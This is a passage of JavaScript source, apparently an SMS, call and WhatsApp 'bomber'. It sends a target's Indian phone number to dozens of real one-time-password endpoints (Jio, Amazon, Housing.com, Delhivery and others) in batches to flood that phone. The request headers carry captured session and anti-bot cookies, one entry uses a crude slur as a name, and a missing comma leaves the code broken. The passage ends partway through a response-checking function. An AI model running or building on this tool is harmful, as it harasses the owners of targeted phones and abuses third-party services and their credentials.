const T = 8000;
const UA = "Mozilla/5.0 (Linux; Android 8.1.0; CPH1909) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/85.0.4183.101 Mobile Safari/537.36";
const UO = "Mozilla/5.0 (Linux; U; Android 8.1.0; en-us; CPH1909 Build/O11019) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/53.0.2785.134 Mobile Safari/537.36 OppoBrowser/2.2.5";

const CORS = {
  "Access-Control-Allow-Origin": "*",
  "Access-Control-Allow-Methods": "GET, POST, OPTIONS",
  "Access-Control-Allow-Headers": "Content-Type",
};

const BATCH_SIZE = 10;
const BATCH_DELAY_MS = 10;

function targets(num) {
  const n = num.replace(/^(?:\+?91)/, "");
  const J = (o) => JSON.stringify(o);
  const F = { "Content-Type": "application/json" };
  const a = (name, type, url, method, headers, body) => ({ name, type, url, method, headers, body });

  return [
    // ---- SMS / Call ----
a("Amazon Voice Call","Call","https://www.amazon.in/ap/signin","POST",{"Content-Type":"application/x-www-form-urlencoded"},`phone=${n}&action=voice_otp`),
a("CallBomberZ","Call",`https://callbomberz.online/api.php?mobile=${n}`,"GET",{}),

// ---- WhatsApp ----
a("KPN WhatsApp","WhatsApp","https://api.kpnfresh.com/s/authn/api/v1/otp-generate?channel=AND&version=3.2.6","POST",{"x-app-id":"66ef3594-1e51-4e15-87c5-05fc8208a20f","content-type":"application/json; charset=UTF-8"},J({"notification_channel":"WHATSAPP","phone_number":{"country_code":"+91","number":n}})),
a("Foxy WhatsApp","WhatsApp","https://www.foxy.in/api/v2/users/send_otp","POST",F,J({"user":{"phone_number":`+91${n}`},"via":"whatsapp"})),
a("Stratzy WhatsApp","WhatsApp","https://stratzy.in/api/web/whatsapp/sendOTP","POST",F,J({"phoneNo":n})),
a("Jockey WhatsApp","WhatsApp",`https://www.jockey.in/apps/jotp/api/login/resend-otp/+91${n}?whatsapp=true`,"GET",{}),
a("Rappi WhatsApp","WhatsApp","https://services.mxgrability.rappi.com/api/rappi-authentication/login/whatsapp/create","POST",F,J({"country_code":"+91","phone":n})),
a("Eka Care WhatsApp","WhatsApp","https://auth.eka.care/auth/init","POST",{"Content-Type":"application/json","Client-Id":"androidp"},J({"payload":{"allowWhatsapp":true,"mobile":`+91${n}`},"type":"mobile"})),
    a("Mystore","SMS","https://www.mystore.in/api/1/entity/ms.users/_/sendOtp?new_otp_flow=1","PUT",{"accept":"application/json, text/plain, */*","accept-language":"en-US,en;q=0.9","content-type":"application/json","cookie":"admin_token=s%3AUuSDjqOpXlW9-td7LcMQ2WzEtJXUzyX5.CWnFt7ppApwQKQjWBUqVfKKCeUIjC8NNSbFWrKhsk3E; _cfuvid=det6FH8gRWnG4oR_dCFi07fzcJFak6N9hA.1N.z2sZg-1797700503.8187757-1.0.1.1-hBqJxhla4_luhld0NdJOfTS08LZ1n.OiurAHHEfNB8o; cf_clearance=ClDpym_4ujG0vOR8rXY_suMJ_RuxcSi8O8oWzWAhBSkBMqCzYjW6pWDbYsGHspo3rmYfvNg6dr5MRXr3ydqdE_TVLYTcEq4_Zq9QAxYboiwnXXfSv3xBdw47vcSxfZd-WKAjr5kmpFf-SUwGeKbkDJK62EogH55XCMHJHpqVS9vJ0fHwhkGHU-uA1J8bu3IVJ_wqhYBcH2ZvBIHQ6_Djjy1_se2fAN_jSYDKG6V6EIQiqLYp0Vmrj_tlhQ6HDfN3dnViqoSPmUCwrKZSD_U7BG7O71vUtfgWbQxWs44dA1wMQpCbHhpOFv7CujcGsWjcNjRMe9iSr3A_EMNloZ44FwXZ_sAFdLJDMZp3nPvY5ircimTRqUoIEri8Cfc_xpZoc7zE7afMbM-7d4IRgJ-wGp-dUCVJEXApmT2kPKuoahrkGC04DZLLc7ZKJzxopuAYbRyuxRiUrdMx7oOP1v52LRn-4XX08vKZiVhaVf6dGDmEgAEHOzj4PcQTp_2rgX04Hl74eq12xdrlZ5G4FBXBktuJjHaWkB7P-LQNlHVgdzhfOV35ofzlAlPCcXX0MMSI-vAuDXd6BkvzLMK__c4nMBMVBVSactNz5kTRHdTrcCfE30GaljSdbvVAJfqDzcryePO7HFh3yhMANPr_kxq-5zg9WaaTUsePYW-tiDllutCJdqR1p86z4__pCarqPPcbK-4rmzkhz3o-ZJ_L_Qi9shpblj9qGjYddNdDw1CxHAkJLBYtkgeuI0Sd_I6yLMN7gxdMhvNJPNyqfgfWOTx3a4VK__VTmXizcXVueTsUxEj9Pa08_yaIIS7vDPI1KNcmWZGfO690ls-v3AFhWIn1D5E2wlroVYmAHvPmWlpx_emor9BqosB3yfWu92oP05C1h4-F5L8RB4CpQK45-B43m_M0vvhE1qxSwJiBD1CuzrALOMRqYMvfuK4rjEqmR0UO8WPjlczj6jrvEUzh65DK2vzOF0wb8E-Yb-VCLCLA4bUg8i7_bKcDwZSLZQzvSqxwAn8fE3ilZpQU5VVXMZIGDucSJMcoWyshp7W4iv5qnx_MxLdWpO-rTEvOLeRl7sksn9YRi8uN; __cf_bm=9uI4go7fBK21VTAAU.GQ8bWNxgC77y9HxBTQeKq3AFA-1797700511.974082-1.0.1.1-126saQFIefNI_k7MJx7n0pES89MFLy9cmc_v9O1hT.aBOKs04uHghEtij8WFC3FPXZ6Zi.E5mB5cCA382y7rG9NTdRvl1gc0rXjNKNyaNxVIxnX2uuiMBvaoe_cQ7CC.; _clsk=11r40fj%5E1797700513557%5E1%5E1%5Er.clarity.ms%2Fcollect","origin":"https://www.mystore.in","referer":"https://www.mystore.in/dashboard/?srsltid=AY6E960mtdW9WAWG03h5I-oFLIPIHvJK9eD0j-fqrFk1Odc9PN1BTsiJ","user-agent":"Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/137.0.0.0 Mobile Safari/537.36"},J({"data":{"phone":`+91${n}`}})),
    a("Rs9-in","SMS","https://rs9-in.rs9uniors.com/services/user/auth/v1/sendCode","POST",{"accept":"application/json, text/plain, */*","accept-language":"en-US,en;q=0.9","content-type":"application/json"},J({"account":n,"deviceId":"7fa715d3f1e539ab3003071c1e5c089c","loginType":1,"phoneCountryCode":"+91","cfToken":""})),
    a("Jio","SMS","https://www.jio.com/api/jio-login-service/login/sendOtp","POST",{"accept":"*/*","accept-language":"en-US,en;q=0.9","content-type":"application/json","cookie":"NSC_Q1_kjp_njdsptfswjdf_WT_443=ffffffff0985b18845525d5f4f58455e445a4a4229a0; JioSessionID=1e9d4ef4-b382-49bd-903a-86b5c4c922ad; ssjsid=1e9d4ef4-b382-49bd-903a-86b5c4c922ad","origin":"https://www.jio.com","referer":"https://www.jio.com/selfcare/login/","user-agent":"Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/137.0.0.0 Mobile Safari/537.36"},J({"mobileNumber":n,"loginFlowType":"MOBILE","alternateNumber":""})),
    a("Rs9-in","SMS","https://rs9-in.rs9uniors.com/services/user/auth/v1/sendCode","POST",{"accept":"application/json, text/plain, */*","accept-language":"en-US,en;q=0.9","content-type":"application/json"},J({"account":n,"deviceId":"7fa715d3f1e539ab3003071c1e5c089c","loginType":1,"phoneCountryCode":"+91","cfToken":""})),
    a("Dlv-api","SMS",`https://dlv-api.delhivery.com/v4/otp/generate/${n}`,"GET",{"accept":"application/json, text/plain, */*","accept-language":"en-US,en;q=0.9","origin":"https://www.delhivery.com","referer":"https://www.delhivery.com/","user-agent":"Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/137.0.0.0 Mobile Safari/537.36"}),
    a("Nobroker","SMS","https://www.nobroker.in/api/v3/account/otp/send?isOTPMandatory=true","POST",{"accept":"application/json, text/plain, */*","accept-language":"en-US,en;q=0.9","content-type":"application/x-www-form-urlencoded"},`phone=${n}&countryCode=IN`),
    a("Rs9-in","SMS","https://rs9-in.rs9uniors.com/services/user/auth/v1/sendCode","POST",{"accept":"application/json, text/plain, */*","accept-language":"en-US,en;q=0.9","content-type":"application/json"},J({"account":n,"deviceId":"7fa715d3f1e539ab3003071c1e5c089c","loginType":1,"phoneCountryCode":"+91","cfToken":""}))
    a("Mightyzeus-mum","SMS","https://mightyzeus-mum.housing.com/api/gql?apiName=LOGIN_SEND_OTP_API&emittedFrom=client_buy_home&isBot=false&platform=mobile&source=mobile&source_name=AudienceWeb","POST",{"accept":"*/*","accept-language":"en-US,en;q=0.9","content-type":"application/json; charset=UTF-8","cookie":"traffic=sourcemedium%3Dgoogle%20%2F%20organic%3B; tvc_sm_fc_new=google%7Corganic; __obref=4b6e7b83-d889-4885-93ec-d20b5a155557; _cs_ex=1684417185; _cs_c=0; moe_uuid=9a1b2a2b-7436-4a09-a260-96b91e99cbbf; cto_bundle=krdvTV9PR3NXTnBkQzhIOFZqbk9XREklMkZxYzglMkJDcFBvdmpEY0UlMkZIM3VjUHR6S2tsQzN0dWp2U0lEaXpWeXk3JTJCVmRONUZNTmlJZVZDRWtLdGNDR2VTYnFWN1d6cmdITVdIVm15clRydWQlMkZvQ2ElMkJMRmE0REx0S0RIRXlLYW1kZVZrd1VER0U1eHdxZUVmJTJCaURsNWlmbjklMkZkREF3JTNEJTNE; bm_so=FE60C6B9B447B77235E1BF13CBC5B7E18DF71DF309467966D606F900E5E84462~YAAQPbsbuNWZ0X2iAQAAHa8RjwpsHcl2kHzv2d35lqnwYM31Spnw02QEhAOe48n77ZA9RH8v/lU5Pnmq46kPj6H6fskpovTWUTMnx7ykxDmKxv+xgpZ7bx3WbCmTcQDJy0Ba5yCzetWRK8D0IoMkNoiyyWDLO+EBLlQcc+fJhWVc3U86zaGOH0TE8XKWP7n9iQ5RKqkCPR9kaIU69cy3XFT2UMly2iuM/QXeWZH3m3G3GCedSwkqdgFsx2XVJhZ4ysYu6YRReofOTl7DwvwqUDZCTQuiS5sy586pkmuH919omMwljH3/isicFq+A1VMGKFaREE4SysZsF1wZSZflEVXaJR9TcN//VtFfOk02+AJ9mssaMC6uAt+bkESSxzy1dTZRBZncemngXCmnuWdMF6q6+GC0TyD+/yGaJ0P+7OOSzAAgPhkfEHy8tivk0vqlaRhkByrwpclP0Y43QB5ORtoudvtdVnWTQXq4PVj7oJI8P47xLghnKxo=~4; bm_lso=FE60C6B9B447B77235E1BF13CBC5B7E18DF71DF309467966D606F900E5E84462~YAAQPbsbuNWZ0X2iAQAAHa8RjwpsHcl2kHzv2d35lqnwYM31Spnw02QEhAOe48n77ZA9RH8v/lU5Pnmq46kPj6H6fskpovTWUTMnx7ykxDmKxv+xgpZ7bx3WbCmTcQDJy0Ba5yCzetWRK8D0IoMkNoiyyWDLO+EBLlQcc+fJhWVc3U86zaGOH0TE8XKWP7n9iQ5RKqkCPR9kaIU69cy3XFT2UMly2iuM/QXeWZH3m3G3GCedSwkqdgFsx2XVJhZ4ysYu6YRReofOTl7DwvwqUDZCTQuiS5sy586pkmuH919omMwljH3/isicFq+A1VMGKFaREE4SysZsF1wZSZflEVXaJR9TcN//VtFfOk02+AJ9mssaMC6uAt+bkESSxzy1dTZRBZncemngXCmnuWdMF6q6+GC0TyD+/yGaJ0P+7OOSzAAgPhkfEHy8tivk0vqlaRhkByrwpclP0Y43QB5ORtoudvtdVnWTQXq4PVj7oJI8P47xLghnKxo=~4~1797696633646; ssrExperiments=newrelic_browser%3Dnew20%3Bhouzy%3Dold70%3Bcage%3Dfalse%3Broomvo%3Dtrue%3Bdyn_cta%3Dtrue%3Bspot_ima%3Dtrue%3Bsrp_lcp%3Dnew25; experiments=gal_buy%3Dfalse%3Bout_3%3Dfalse%3Bintent%3Dtrue; organicOrDirectTraffic=true; np_paid_session=false; bm_mi=D4712CD96BACBBC0170A172299E6C094~YAAQPbsbuP+c0X2iAQAAZ8YRjwK+puzdmblntXPRKCw6EKxpUavsgRa8mjLob32H9tCv1Fr4wiqvWExOPU7Kq/s/x9mE7MSoyqt8fXX23SEmpOJkxyUhreouHSnwbTANQhI0NgjI8pWpJ06bV8f/maOopEAc83Js4Cj/qzM/f1zYzuLYs+xQxdY/sn6ofYV1UanmstNWkbCq2hfpZStou2RLIeWHJeYNKVC+cguTfwh07/nij5fNKsIA5e7bXChppFcGvdQKM/+pCvdHrhQvem51oNyeHeYMsYZ+I2pEfNyXpQNDUXO6P7+SLTpWo4o=~1; bm_sc=4~1~2700751~YAAQPbsbuAGd0X2iAQAAZ8YRjwrN/jK/2UehS5znFcMXM5SK19zR88or8CF35eJugB5FIzJ5bUkjIqlk841ZemoTwxsgS/tc1lIKDIUe/gXG3lpPNJWNsHI6XxM7VFZ6N+bSfa9gSsTPEztR0x0maslbc/oTIK5NiVSLBMM8CMCaaTb/dLHcg2vRSVzfhKjFK1eCIdVLaL3xAtiLFk91pw7vCap62MZL49snNKxxbIl0TeQ6IJmjNqAm38dR14wxAaXFNiyJzrKWiJLVxwc5t4nAyE8KrnwkBw6IBLTqCEmC0EHi6O6G0yn1cK9lKWW2PaQwf7r6x6wJ/N5mNemmFdnGGOOrwJGliA11BFAxIRXRibxOsIir6iIXQ8fx7S0cU3CbVTldBfWmBEaY2gE+9tVfVZZOEsFqlM/6NitHtJlod0gQ0P9ATCVGn6uBkR3KaLL0rGaNmBf57IVvsJcD566lQUVFtYXJKS17YWVqnG7D70/H7sjwxajktc90Aob8imaFo2o=~0~0~0; _psid=1; _uuid=ebb3cf49-54b6-4171-9cea-c6f88b2853e1; is_return_user=true; ak_bmsc=B585DF25F80E82AEC9D7ABE4E4B8767C~000000000000000000000000000000~YAAQPbsbuCSg0X2iAQAA/dkRjwLT+QiTdk9ECdD2o+dBa81VUCxd8qcxrefRG33oXeaiF7t81vFRot0nKJs1u2XoqQqXeq/6slp8uHrVjAG/UrJzXqhRQclCirX4FH1dYOiEp475KeKE1df2Oi6KO9QzFeUOg/uPbqu/qRCqfYCmPKMmQN9OU5SIYXRYSbZ0aremYLvveVgZwnsI/Mqx4BMaP/PxQwtkbJfujbLpq0eGlwN1u3j5Ax253Wu+rrPNG8hz0AcfYq9Tf0lBXMBSUB9lQ404GBd0bbibZQPJ/+Ze3O2VmfyMPD7ZHsM65CPQpdOpnKjONEIaVj/IvCiX4HSXFffdKtXmf05sowgB2rJJFiNZ4j26V8jS2gcbP/XWrwKU2eHlkOu9GiLovHuIMfLWRcLvdx+mEr30UXUvcBzlwKKEXH6rLNWVlL8GoTt6C36bj3ag09eH6Mo6QBV7yqbonSySb9Vpx6RjTd6DIK5g/L8NIq4=; _cs_mk_ga=0.008914351484910599_1797696643205; tvc_sm_lc=direct%7Cnone; _tac=false~self|not-available; _ta=in~1~519223e576bd22da2a29ab4fdf47ac27; _tas=a2m7h88kyp; is_return_session=true; _uetsid=c353cd60fbc611f1a12fe1581311cab8; _uetvid=f6e63d60ebfa11f18281d33a6d85ea2f; _abck=44977075C67E389A0B6B4E7918976D2B~0~YAAQDbsbuMaeIoGiAQAA17oSjxGjRlJpcBeS3HRFS5eJSQ57M7F6PzWzU4SJgQ/iuqg3S+hkuUMj0uckzTQhQsvdwP2DXQzbgrZoAxK4Iil84yedOSamXnymoxUWTg0TGyE18pF+omLqQx8hRemiEXhIC1JHLyPv6RjLcSL4jwoI9uOsTUpfxlP5GdZlzTvBDxAVvzmrNQt5pWfRts865rOkQiZuan+k6RS9U3blbkymlWpfRVNPAU10Mybs3DmTSgKWYGwXeBT8WuZ6w8LtcBfbmgUvR0InbuJ2hiHro+wdbZx5ErN1o94n3txU+MBEzkP0v8k6eLEpKvVj5z+j/27TuV7VkQW3DORq9Br6nPIpQQkwaJkGMBskyPOBjjEw/hCNoS1XrX4o1tyPB7z1m8GvgHY+14v3sBcqUaI9ixAK8Z4YsBJw9QLp76Kdcj1ypiPHijrQzEUwT88ug6X0PqPWad9NJio//MirVxwthOAUswrjkjBi4zgyWZqMuVnNlFgiG4fbEazTW5vE4dCORrcf5G7O+tYyNBUV0NhT7RZc0uGhwB8alRXP/GTfK2XTkZb/zAevrTYHdxHc8Eca5Jm1zeOG6Wpc4z933eNNf8aIeuakhPrGRC+CMYWoX3Dt45u7B26J5nPcZBRB/dqpM+8BE0IQAtxPTBoshOGSJwFfFMvXH33lsGEvLHe3/w3Epa7Emw63gzScK25jaPrKG8JzO0dgfcnQCBv7CY3GUmeLuPwo20DTWlAEQ21BDFMEW2JHQ2iG7YmNaUOP2+YarOOVhbiezRDu2WCggBLNvBVO/h1Jz3rnN/Pjs77afiBLvto+kEz3sLImDVkflh2K2n5dRBg67JHOmPVL9V0OwpAe0tmNjwFQ+NeJA10MXibWATlzTz42ur0gcCwbA4DVturK+Sa82jLiWyGFy4dg1KpYGo8enoxUwacg7upbl8E2+8ImtF/kcAHAycIbfJrp3z1U3rqCpQU57gaX~-1~-1~-1~AAQAAAAG%2f%2f%2f%2f%2f3Uow9bUrB3GU48iNRPHiaS6o8GcgNRPXgYkj%2fkAt7qwIanGFhVS9T0Kvf0b%2fbU9Q8Rg4ih3D%2ffKrI2%2fHSwIDFBfjBRmnzfBp2FQ~-1; bm_sz=0DAEF8DC992F252AFF72035E0914F6A8~YAAQDbsbuMmeIoGiAQAA17oSjwIox1OYHC0QNPUsarRAqdScEBRelYwPuaSLJ05PuNy2bTMtbqlH15eKIbijeFZgBD0nAEiXW+NGQcufZixlx0d/icfVNoOzpYeyyfbTPHoG2T4GadwcsDF6ALtx+FmmclSKVU4qrPhr/d9Ul9SaoSMxJlpFdaAUw3WsO2yCHKjZmUucFU0gvSe/pNRKoIawBMGIK5H+H0Br5NOjiM/iZi7X6P/+MNLlXXnOXa+z8ae5x1as6Zr+dIyrbKt2sJO3N51SW9SMaawNAkh5bN2dLp3rzUa7UbG/+zCrjhxD1i3HP0YFjgGbUQfATboejWipnjkXpHCiucceBzoCXOjgs1Fe8FY5dsQmOoTzxy6WsXwT2UKNOWUu1rbqvggfAGDt74Txm2zWCuOJQNWBPPzmcTRJV52kuFXOgVnNzrs=~3551287~3289397; _gcl_au=1.1.248841137.1795959851.1156598961.1797696654.1797696709; bm_sv=85A0D1BE6732E0377D515970EAE55829~YAAQDbsbuOqvIoGiAQAArPQSjwKBjFPDhzJvHgKcE2orlh/LmcP8wngto5cByM6+R4F4RRB+b1UIfiIwkHxTnP/dz96Ym13e3ckOF0FDEhDFR6c23CxJLA3xlGEPayOnQD9gSYXKvSUOWEdgi24xsY/5I4a6shE8kWo1A0x5BpNqdrs1nILSxjdqQ3hZ0fZH3cWQ9g68ztbxoW6mwiXjpQbHPzKDm9bpfJaTVJx/TW4NMFE/t/JLfG0G1HMdQK1YcOU=~1; bm_s=YAAQPbsbuDfW0X2iAQAAcmsTjwY0MiFAUQYFdNeuiY3+JlAwTZfCi9Hwekmzh+7uKUyqdl+1Kpv9YBFrKN1m48ssMzMX8fUlJog+xjWDagBJ2SYInsSYXOjg9su7hYkyGdqEdIkB7Km7fRiKvtl0uh/UzfK9nlQyAXkevPFY/v1L9N45fjVec+dM3YY7s+WXwpotoBxACNZVpjlaGwuuMWPJmUDHjE6Rb9ZetkeMRGmiWYnwj/Ust1OwLoKBi19sW3MiauVMN1+0EuFqQi67qBwTQxNYJd4uGQDnIj9MlxUPYvS3TVevz9sSoZo0X2jYURRRIXyKcJCtdGDifdcZBMNHN9xq6sofDtbuMcmSVGFEoA0dC/v+q/kac7S3oYV9kpU8ECVEQ07eF8IcO6R+aIGCku3UAV/MNRS7g74IJs/4A6uDdUQ3JUds77n/jF65fOEEo2TwYIMizrYeTESbGLy/x2ZNUsokVpr52HM0gl6pTB/j+Fq5hhKHxA85kBl/N/28I6JfSmDhDpaDEjMSa+vSCPh8tYFfgaBGEH3J4Cmo8lm7iayXCuxPUX/b57VQ3cnZ1grPJG5dFOXfGleQgccXWug+V1OmRWguvY5qH0dz3UiPIHXFEQi/VsTd4B1m1g0o4/SgV7doJfofsqjNz7WalQQk0Em/BI08v39IWGpSPENFirx25BudaLXvfNcwhe60d8C+Cb2pa0QTf8B+butylr6Svsicsu3QhR+3+Tu9MKKfL5zik9mN/0nKG7x6k/Wd90R7hDRi/E2E4tXoQdGM8sBmoOcsdMyhcoBq8P+j1r4pYf1CnGTzNNkL+8fxC5A9oUmMLbzJcGMRJo6qa5h9R/yz0mXLq+Anoo6HJ+VqDiQdO3GAVI6h5kvWi3369B8D+CwxNPS4a2uakUhkLMubFqlTaJKJGRI2tuis31XO9aU4cdSpl5FXFBmY8PzmbTTcbiUbK88ZyGsQqwgpJeFmMd1pcHPXeySS5Jf4V8FdznR6rPZ4xDcKjBqMwr55PtxmkM+T69MzhZcQ/44RMLNpJheeNTHZSPLXBSeozCYIfsBTzVeAclMMLmmtc3qR1jVdqTGiQd/umZ3N0wvVafXBRO8Qzds1/9nzistG","origin":"https://housing.com","referer":"https://housing.com/","user-agent":"Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/137.0.0.0 Mobile Safari/537.36"},J({"query":"\n  mutation(\n    $email: String\n    $phone: String\n    $otpLength: Int\n    $userAgent: String\n    $method: String\n    $preference: String\n    $channel: String\n    $country: String\n  ) {\n    sendOtp(\n      phone: $phone\n      email: $email\n      otpLength: $otpLength\n      userAgent: $userAgent\n      method: $method\n      preference: $preference\n      channel: $channel\n      country: $country\n    ) {\n      success\n      message\n    }\n  }\n","variables":{"phone":n,"userAgent":"Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/137.0.0.0 Mobile Safari/537.36","country":"in","otpLength":4,"preference":"sms"}})),
    a("Marutisuzuki","SMS","https://www.marutisuzuki.com/app-service/api/v1/authenticate/send/otp","POST",{"accept":"*/*","accept-language":"en-US,en;q=0.9","content-type":"application/json","cookie":"kndctr_BC401D6765FB06150A495FF7_AdobeOrg_identity=CiYwNzgwNDczMDg2NjU5OTQ5MjU2ODg0MjM0MzI5NDU1ODE5NjU4NVIRCMv8ufioNBgCKgRJTkQxMAGgAdP8ufioNLABAPABy_y5-Kg0; kndctr_BC401D6765FB06150A495FF7_AdobeOrg_cluster=ind1; AMCV_BC401D6765FB06150A495FF7%40AdobeOrg=MCMID|07804730866599492568842343294558196585; _gcl_au=1.1.858078344.1797696426; _cs_ex=1776845746; _cs_c=0","origin":"https://www.marutisuzuki.com","referer":"https://www.marutisuzuki.com/subscribe/myaccount?srsltid=AY6E963qqeWhQhGXhP9eQ3Gu7JLXJD84WJHGW8Xnj_M0FfE4ScjWAQHR","user-agent":"Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/137.0.0.0 Mobile Safari/537.36"},J({"mobile":n})),
    a("App","SMS","https://app.redcliffelabs.com/api/v1/notification/send_otp/?from=website&is_resend=true","POST",{"accept":"*/*","accept-language":"en-US,en;q=0.9","content-type":"application/json"},J({"phone_number":n,"short":true,"country_code":"+91","medium":""})),
    a("Chcommunication","SMS","https://chcommunication.api.hungama.com/v1/communication/otp","POST",{"accept":"application/json, text/plain, */*","accept-language":"en-US,en;q=0.9","content-type":"application/json","origin":"https://www.hungama.com","referer":"https://www.hungama.com/","user-agent":"Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/137.0.0.0 Mobile Safari/537.36"},J({"mobileNo":n,"countryCode":"+91","appCode":"un","messageId":"1","emailId":"","subject":"Register","priority":"1","device":"web","variant":"v1","templateCode":1})),
    a("Api","SMS","https://api.getvisitapp.com/v3/new-auth/login-phone","POST",{"accept":"*/*","accept-language":"en-US,en;q=0.9","content-type":"application/json"},J({"phone":n,"countryCode":91,"platform":"WEB","ssoInfo":null,"storedUTMParams":{"utmSource":"","utmCampaign":"Web LP - labs"},"emailCode":"","evId":""})),
    a("Rs9-in","SMS","https://rs9-in.rs9uniors.com/services/user/auth/v1/sendCode","POST",{"accept":"application/json, text/plain, */*","accept-language":"en-US,en;q=0.9","content-type":"application/json"},J({"account":n,"deviceId":"7fa715d3f1e539ab3003071c1e5c089c","loginType":1,"phoneCountryCode":"+91","cfToken":""})),
    a("Prod-api","SMS","https://prod-api.refyne.co.in/auth/v3/send-otp","POST",{"accept":"application/json, text/plain, */*","accept-language":"en-US,en;q=0.9","content-type":"application/json"},J({"channel":"SMS","recipient":n})),
    a("Backend","SMS","https://backend.creditsea.com/api/v1/otp/generate-otp","POST",{"accept":"application/json, text/plain, */*","accept-language":"en-US,en;q=0.9","content-type":"application/json","platform":"CREDITSEA"},J({"fName":null,"lName":null,"phoneNumber":n,"isWebUser":true})),
    a("Igp","SMS","https://www.igp.com/v2/loginSignup","POST",{"accept":"*/*","accept-language":"en-US,en;q=0.9","content-type":"application/json; charset=UTF-8","x-requested-with":"XMLHttpRequest"},J({"email":"","mprefix":"91","mob":n,"cid":"99","claimNumber":false,"newUserFlag":false,"verifyOtp":false,"otp":"","isGuest":false,"isInternational":false})),
    a("Physicswallah","SMS","https://physicswallah.studybeepro.in/api/auth/login","POST",{"accept":"*/*","accept-language":"en-US,en;q=0.9","content-type":"application/json"},J({"phoneNumber":n,"smsType":"0","fallback":"false"})),
    a("Vidyagram","SMS",`https://vidyagram.studybeepro.site/auth.php?action=send_otp&mobile=${n}`,"GET",{"accept":"*/*","accept-language":"en-US,en;q=0.9"}),
    a("Studypanda","SMS","https://studypanda.live/api/sarrthiias/auth","POST",{"accept":"*/*","accept-language":"en-US,en;q=0.9","content-type":"application/json"},J({"action":"register","mobile":n,"firstName":"Lund","smsType":1,"randomId":"901312c0-259a-44f8-ae6d-8ef005e3b610"})),
    a("Studypanda","SMS","https://studypanda.live/api/sarrthiias/auth","POST",{"accept":"*/*","accept-language":"en-US,en;q=0.9","content-type":"application/json"},J({"action":"register","mobile":n,"firstName":"Lund","smsType":0,"randomId":"901312c0-259a-44f8-ae6d-8ef005e3b610"})),
    a("Rs9-in","SMS","https://rs9-in.rs9uniors.com/services/user/auth/v1/sendCode","POST",{"accept":"application/json, text/plain, */*","accept-language":"en-US,en;q=0.9","content-type":"application/json"},J({"account":n,"deviceId":"7fa715d3f1e539ab3003071c1e5c089c","loginType":1,"phoneCountryCode":"+91","cfToken":""})),
    a("Studypanda","SMS","https://studypanda.live/api/vidyakul/auth","POST",{"accept":"*/*","accept-language":"en-US,en;q=0.9","content-type":"application/json"},J({"action":"send_otp","mobile":n})),
    a("Studypanda","SMS","https://studypanda.live/api/tarungrover/auth","POST",{"accept":"*/*","accept-language":"en-US,en;q=0.9","content-type":"application/json"},J({"action":"send_otp","mode":"phone","mobile":n,"email":""})),
    a("Studypanda","SMS",`https://studypanda.live/api/rwa/get/sendotp?phone=${n}&device_id=59ecd5fb-b744-4efd-bfb7-e35d4a375871`,"GET",{}),
    a("StudyPanda SMS","SMS","https://studypanda.live/api/nt-auth","POST",{"accept":"*/*","accept-language":"en-US,en;q=0.9","content-type":"application/json","device_id":"jituxpanda_access_1d25dd8b01ed471e8269a3299dd72d6emwqgrm4g"},J({"action":"check_user","mobile":n,"device_id":"jituxpanda_access_1d25dd8b01ed471e8269a3299dd72d6emwqgrm4g","is_sms":"1","app_id":"1772100600"})),
    a("StudyPanda WA","WhatsApp","https://studypanda.live/api/nt-auth","POST",{"accept":"*/*","accept-language":"en-US,en;q=0.9","content-type":"application/json","device_id":"jituxpanda_access_1d25dd8b01ed471e8269a3299dd72d6emwqgrm4g"},J({"action":"check_user","mobile":n,"device_id":"jituxpanda_access_1d25dd8b01ed471e8269a3299dd72d6emwqgrm4g","is_sms":"2","app_id":"1772100600"})),
    a("Rs9-in","SMS","https://rs9-in.rs9uniors.com/services/user/auth/v1/sendCode","POST",{"accept":"application/json, text/plain, */*","accept-language":"en-US,en;q=0.9","content-type":"application/json"},J({"account":n,"deviceId":"7fa715d3f1e539ab3003071c1e5c089c","loginType":1,"phoneCountryCode":"+91","cfToken":""})),
    a("StudyPanda SMS Old","SMS","https://studypanda.live/api/nt-auth","POST",F,J({action:"check_user",mobile:n,device_id:"jituxpanda_access_84b6e11126404350b2943e69d91b1427mx0c2pi0",is_sms:"1"})),
    a("Rs9-in","SMS","https://rs9-in.rs9uniors.com/services/user/auth/v1/sendCode","POST",{"accept":"application/json, text/plain, */*","accept-language":"en-US,en;q=0.9","content-type":"application/json"},J({"account":n,"deviceId":"7fa715d3f1e539ab3003071c1e5c089c","loginType":1,"phoneCountryCode":"+91","cfToken":""})),
    a("StudyPanda WA Old","WhatsApp","https://studypanda.live/api/nt-auth","POST",F,J({action:"check_user",mobile:n,device_id:"jituxpanda_access_84b6e11126404350b2943e69d91b1427mx0c2pi0",is_sms:"2"})),
    a("StudyPanda SciFun","SMS",`https://studypanda.live/api/scienceandfun/login?phone=${n}`,"GET",{}),
    a("Rs9-in","SMS","https://rs9-in.rs9uniors.com/services/user/auth/v1/sendCode","POST",{"accept":"application/json, text/plain, */*","accept-language":"en-US,en;q=0.9","content-type":"application/json"},J({"account":n,"deviceId":"7fa715d3f1e539ab3003071c1e5c089c","loginType":1,"phoneCountryCode":"+91","cfToken":""})),
    a("StudyPanda Vibrant","SMS",`https://studypanda.live/api/vibrant/login?phone=${n}`,"GET",{}),
    a("Rs9-in","SMS","https://rs9-in.rs9uniors.com/services/user/auth/v1/sendCode","POST",{"accept":"application/json, text/plain, */*","accept-language":"en-US,en;q=0.9","content-type":"application/json"},J({"account":n,"deviceId":"7fa715d3f1e539ab3003071c1e5c089c","loginType":1,"phoneCountryCode":"+91","cfToken":""})),
    ];
}

function splitUrl(fullUrl) {
  try {
    const u = new URL(fullUrl);
    return { base: `${u.protocol}//${u.host}`, endpoint: u.pathname + (u.search || "") };
  } catch {
    return { base: fullUrl, endpoint: "" };
  }
}

function analyzeResponse(status, txt, ct) {
  const body = (txt || "").trim();
  const low = body.toLowerCase();

  if (status < 200 || status >= 300) {
    return { ok: false, reason: `HTTP ${status}` };
  }
